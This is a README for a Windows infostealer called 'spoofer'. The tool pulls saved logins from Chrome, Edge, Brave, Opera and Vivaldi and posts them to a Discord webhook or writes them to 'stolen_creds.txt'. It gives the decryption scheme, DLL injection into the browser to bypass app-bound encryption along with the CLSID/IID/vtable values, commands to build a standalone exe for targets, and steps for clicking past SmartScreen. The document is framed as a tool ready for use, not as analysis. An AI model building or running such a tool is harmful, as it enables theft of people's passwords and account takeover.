# spoofer

Windows tool that pulls saved logins (site, email, password) out of installed
Chromium-based browsers — Chrome, Edge, Brave, Opera, Vivaldi — and posts them
to a Discord webhook (or a local text file).

## Requirements

- Windows 10/11
- Python 3.9+
- `pip install pycryptodome`

## Usage

```bat
python spoofer.py
```

Results are sent to the webhook configured in `DEFAULT_WEBHOOK` (top of
`spoofer.py`). To point it somewhere else without editing the file:

```bat
set WEBHOOK=https://discord.com/api/webhooks/xxx/yyy
python spoofer.py
```

If no webhook is set, output goes to `stolen_creds.txt` next to the script,
one tab-separated line per login: `site <TAB> email <TAB> password`.

## How it works

- **Older secrets** (`v10` / `v11`): DPAPI unwraps `os_crypt.encrypted_key`,
  then AES-GCM (`nonce = blob[3:15]`, ciphertext `blob[15:-16]`, tag `blob[-16:]`).
- **Newer secrets** (`v20`): stored as app-bound blobs keyed by
  `os_crypt.app_bound_encrypted_key`. That key can only be unwrapped by the
  browser's elevation service, and only when the call comes from inside the
  matching browser process. The DLL embedded as `ABE_DLL_B64` is injected into
  that process with `CreateRemoteThread` + `LoadLibraryA` and calls
  `IElevator::DecryptData` with the right CLSID / IID / vtable slot:

  | Browser | CLSID | IID | slot |
  | --- | --- | --- | --- |
  | Edge | `{1FCBE96C-1697-43AF-9140-2897C7C69767}` | `{12B23868-6DCD-4D1A-AD4C-65B0285201FC}` | 8 |
  | Chrome | `{708860E0-F641-4611-8895-7D867DD3675B}` | `{1BF5208B-295F-4992-B5F4-3A9BB6494838}` | 5 |

  Only the confirmed slot is called — probing other slots crashes the browser.
- Login databases are copied to a temp dir before reading (`Cookies` is locked
  while the browser runs; `Login Data` copies fine).

## Build a standalone exe

```bat
pip install pyinstaller
pyinstaller --onefile --console --name spoofer --distpath dist --workpath build --specpath . --noconfirm spoofer.py
```

Output: `dist\spoofer.exe` (~14.5 MB, no Python needed on the target).

## Notes and limitations

- The exe is **unsigned**. SmartScreen will warn ("unknown publisher" →
  More info → Run anyway) and antivirus may quarantine it — reading browser
  credential databases and injecting a DLL into the browser is, behaviourally,
  what a credential stealer does.
- Tested end-to-end against real data for **Edge and Chrome**. Brave, Vivaldi
  and Opera use the same code path but were not validated against saved logins.
- The `v20` path only decrypts what the elevation service will unwrap for the
  calling browser process; a browser with a different elevation setup may fail.
- The script contains only its own logic — no persistence, no scheduled task.
- **`DEFAULT_WEBHOOK` is hardcoded in `spoofer.py`.** Anyone who reads the file
  can post to that webhook. Keep the repo private, or move the URL to an env
  var before publishing.
- `stolen_creds.txt` contains plaintext credentials and is gitignored. Never
  commit it.
